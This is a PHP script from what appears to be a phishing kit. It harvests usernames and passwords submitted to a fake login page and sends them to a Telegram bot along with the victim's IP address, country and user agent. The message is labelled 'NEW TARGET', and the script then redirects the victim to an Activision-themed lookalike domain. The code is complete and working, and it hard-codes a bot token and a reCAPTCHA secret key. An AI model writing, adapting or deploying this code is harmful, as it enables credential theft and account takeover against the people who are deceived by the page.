<?php
// Function to get the real IP address of the user and country
function getUserIp() {
    if (isset($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        $ip = $_SERVER['HTTP_CF_CONNECTING_IP'];
    } elseif (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ipList = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        $ip = trim($ipList[0]);
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }

    // Use ipinfo.io to get country information
    $ipDetails = json_decode(file_get_contents("http://ipinfo.io/{$ip}/json"));
    $country = $ipDetails->country ?? 'Unknown'; // If country is not available, set as 'Unknown'

    return [$ip, $country];
}

// Function to escape special characters for MarkdownV2
function escapeMarkdownV2($text) {
    $text = str_replace(['\\', '_', '*', '[', ']', '(', ')', '~', '`', '>', '#', '+', '-', '=', '|', '{', '}', '.', '!'], ['\\\\', '\_', '\*', '\[', '\]', '\(', '\)', '\~', '\`', '\>', '\#', '\+', '\-', '\=', '\|', '\{', '\}', '\.', '\!'], $text);
    return $text;
}

// Check if the request method is POST and if it has non-empty form data
if ($_SERVER['REQUEST_METHOD'] === 'POST' && !empty($_POST['username']) && !empty($_POST['password'])) {
    // Get the user's real IP address and country
    list($userIp, $userCountry) = getUserIp();
    $userIp = escapeMarkdownV2($userIp);
    $userCountry = escapeMarkdownV2($userCountry);

    $username = escapeMarkdownV2($_POST['username']);
    $password = escapeMarkdownV2($_POST['password']);
    $recaptcha = $_POST['g-recaptcha-response'];
    if (empty($recaptcha)) {
        die('Error: Please complete the reCAPTCHA.');
    }
    $secretKey = '6LcF5DYqAAAAAM6EMEvaSzV5_tM_DAdHYBrmnFlM';
    $recaptchaValidationUrl = "https://www.google.com/recaptcha/api/siteverify";
    $recaptchaResponse = file_get_contents($recaptchaValidationUrl . '?secret=' . $secretKey . '&response=' . $recaptcha . '&remoteip=' . $userIp);
    $recaptchaResult = json_decode($recaptchaResponse, true);
    if (!$recaptchaResult['success']) {
        die('Error: reCAPTCHA validation failed. Please try again.');
    }

    // Get the user's User Agent
    $userAgent = escapeMarkdownV2($_SERVER['HTTP_USER_AGENT']);

    // Telegram Bot Token and Chat ID
    $botToken = '6LehZd8rAAAAAFstw0WTxbBOt-njEyJoMrxRavgD';
    $chatId = '-1003141943398';

    // Prepare the message to be sent in MarkdownV2 format
    $message = "NEW TARGET\n\nEmail: `" . $username . "`\nPassword: `" . $password . "`\n\nIP: $userIp\nCountry: $userCountry\n\nUser Agent: $userAgent\n\nCoded By 'PouRia&JORGE'";

    // Telegram API URL
    $telegramApiUrl = "https://api.telegram.org/bot$botToken/sendMessage";

    // Initialize cURL
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $telegramApiUrl);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'MarkdownV2'
    ]));

    // Execute cURL request
    curl_exec($ch);

    // Close cURL session
    curl_close($ch);
}

// Redirect to the desired URL
header('Location: https://activisionbox.xyz/success.html');
exit();
?>
